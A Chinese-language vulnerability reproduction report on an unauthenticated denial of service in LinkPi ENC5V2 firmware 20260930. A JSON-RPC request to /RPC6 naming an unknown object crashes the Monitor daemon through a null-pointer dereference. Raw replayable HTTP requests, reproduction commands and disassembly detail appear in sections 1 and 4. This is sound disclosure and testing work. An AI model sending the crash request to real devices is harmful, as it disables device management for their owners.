# VULN-jsonrpc-null-deref-dos —— LinkPi ENC5V2 20260930 JSON-RPC daemon 空指针解引用（`/RPC6` 未认证请求未知对象 → daemon SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5V2（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`）
- 组件：`/link/bin/Monitor`（aarch64 Qt/自研 `JsonRPCServer`，nginx `/RPC6` 反代 127.0.0.1:7020）
- 根因：
  - `Monitor` 的 `JsonRPCServer::call`（libLinkBase 内，ENC5V2 符号 `_ZN13JsonRPCServer4callE7QString5QListI8QVariantE` @ 0x33e60）在 method 名的 object 前缀未登记时新建 QMap 节点并把 QObject* 值写 0（0x34748 `str xzr,[x0,#0x20]` / 0x3474c `str xzr,[x29,#0x60]`），随后 0x34058 `ldr x0,[x29,#0x60]`（=NULL）、0x3405c `ldr x1,[x0]` 对空指针解引用。
  - nginx `/RPC6` 暴露在 80 端口且不做鉴权。
- 触发：未认证 `POST /RPC6`，JSON-RPC method 为未知对象（如 `rpcz_12152b72.no_such_method`）→ daemon 崩溃；之后请求返回 502。
- 可观察现象（实测）：
  - 基线：`remote.getState` → 200 `{"result":null}`（ENC5V2 Monitor 只注册了 `remote` 对象；实测 `gpio.getState` → 502 且进程 SIGSEGV）。
  - 触发后：同一 method 再请求返回 502，且基线 `remote.getState` 也 502（daemon 已崩）。
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（66 帧，sha256 `fd5e9629fdb5af9f1f0b75bab4e32595c2af62d3932e8ad7d2b0bafbf8d68bb4`）、`poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 Monitor）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 Monitor：`QT_QPA_PLATFORM=minimal QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms /link/bin/Monitor`（容器无 `/dev/fb0`，`/etc/profile` 默认 `QT_QPA_PLATFORM=linuxfb:fb=/dev/fb0`）。
- 与 ENC1 的差异：ENC5V2 Monitor 的 `RPC::initRPC` 只注册 `remote` 对象（`gpio` 对象不存在），因此本 PoC 的基线请求用 `remote.getState`；空指针解引用路径相同。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；Monitor 在真机是否被守护循环拉起（会恢复）未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc5v2-20260930.zip`（192,652,310 字节，与 HTTP Content-Length 一致，
  来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc5v2-20260930.zip`）
  - zip sha256：`e3703a0de0e150d22e1f1ac64a58b4048c213b1401d0deb85817ef6a3b57772e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4261，392,816,600 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`0c950ae791054c721e85e395462d7b95e98814c62c10efb5f7f889eb5282e290`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`42cc5c55b5ada6c5f6b4f858c859d5cb1fbb618e5d8a7ed5c9201582858b9da7`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib64` 下 glibc 2.29；`/link/bin/NetManager`、`/link/bin/Monitor` 为 aarch64 ELF，
    not stripped），在 linux/arm64 容器里原生运行（仅 UPX 加壳的 nginx/php-fpm 走 qemu-user）。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCSHV2 / ENC4(HI3531DV200) 20260930 **逐字节一致**
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：`/link/shell` 与 ENCSHV2 20260930 只差 `cron.sh`（`ntpd` 参数 `-qNnd` 与开机
    `reboot` 段不同）与 `init/chip.sh`（芯片初始化）；`/usr/nginx/conf`、`/usr/php/etc` 逐字节一致；本固件另有 `link/shell/*.swp`。
  - 芯片/机型：`hardware.json` `fac=ENC5V2`、`model=ENC5V2`、`chip=SS528V100`、`interfaceV` 5 路 HDMI
    （`HDMI-1`..`HDMI-5`），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.mux=bspmm 0x010FF0048 0x0`、
    `gpio.index=201`；启用了 `portCtrl=false`、`button=false`，`function.ndi/srt/hls/intercom/remote=true`。
  - `/link/bin/Monitor` 存在且 `app.sh mk_mon_monitor()` 对 `SS528V100` 会返回 `sleep 3 && /link/bin/Monitor`
    （排除列表只有 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610）；nginx `/RPC6` → 127.0.0.1:7020。
- **镜像**：`linkpi-enc5v2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；`/link/bin/*` 等 aarch64 glibc 二进制原生运行；
    厂商 `usr/nginx/sbin/nginx` 与 `usr/php/sbin/php-fpm` 是 **UPX 3.94 加壳**的 aarch64 静态 ELF，
    在本机（Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，故用 `/qemu-aarch64-static`
    运行（与 ENC4 HI3531DV200 机型同一处理）；nginx 原路径放 3 行 shim 让 PHP 里的 in-guest exec 也走 qemu；
    厂商二进制本身未改。`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `$QEMU /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 / ENCSHV2 20260930 的差异**（迁移对照用）：
  1. 芯片 **SigmaStar SS528V100**（ENC1 为 HI3520DV400、ENCSHV2 为 SS524V100），本次为首个该芯片的 LinkPi 机型；
     二进制为 **aarch64**（/lib64 glibc 2.29），vendor daemon 为 SS528V100 对应构建（sha256 与友商机型不同）；
  2. `/link/webflex` 全部 PHP 与 ENC1 / ENCSHV2 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2）——其 `tar` 拒绝创建 symlink 成员；
  4. `/link/bin/Monitor` 存在：`RPC::initRPC` 只注册 `remote` 对象（`gpio` 对象未登记，实测 `gpio.getState`
     → 502 且 daemon SIGSEGV），`JsonRPCServer::call` 空指针解引用路径仍在（符号 @ 0x33e60，解引用点 0x3405c）；
  5. `hardware.json` `gpio.type=sysfs`；5 路 HDMI 输入（非 SDI 机型）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 Monitor（容器无 `/dev/fb0`，`/etc/profile` 默认 `QT_QPA_PLATFORM=linuxfb:fb=/dev/fb0`，故以 `QT_QPA_PLATFORM=minimal` 启动）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5v2_20260930 linkpi-enc5v2:20260930
PORT=$(docker port linkpi_enc5v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc5v2_20260930 sh -c '. /etc/profile; export QT_QPA_PLATFORM=minimal QT_QPA_PLATFORM_PLUGIN_PATH=/usr/qt/plugins/platforms; /link/bin/Monitor > /tmp/monitor.log 2>&1'
# 等 /RPC6 remote.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC6` | 200 | 58 |
| 19 | `GET /dashboard.php` | 302 |  |
| 32 | `POST /RPC6` | 502 | 157 |
| 46 | `POST /RPC6` | 502 | 157 |
| 59 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC6` 已注册对象 + 未知函数 → HTTP 200 `{"result": null}`（daemon 存活，分发正常）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 70
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-66a70ad3da87cc57d273de2c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "remote.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-66a70ad3da87cc57d273de2c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=42038d718c2928e60ec6379d886737bb; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC6` 方法名的对象前缀是未注册对象 → `{<random>.no_such_method}` → 502（`/link/bin/Monitor` 段错误崩溃）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-66a70ad3da87cc57d273de2c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_12152b72.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 4 步：验证：再发基线的已知方法 → 仍 502（daemon 没有自行恢复）

```http
POST /RPC6 HTTP/1.1
Accept-Encoding: identity
Content-Length: 70
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-66a70ad3da87cc57d273de2c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "remote.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-66a70ad3da87cc57d273de2c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=532b1f649d5fbf3bfb9698ebf44d601b; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-dos.pcap`：**66 帧**；sha256 `fd5e9629fdb5af9f1f0b75bab4e32595c2af62d3932e8ad7d2b0bafbf8d68bb4`
- nonce：`RV-66a70ad3da87cc57d273de2c`（MANIFEST 同名；PCAP 原始字节出现 **5** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57767`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC6 remote.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC6 method rpcz_12152b72.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat remote.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端崩溃面。
- 真机守护循环下 Monitor 的恢复时间。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
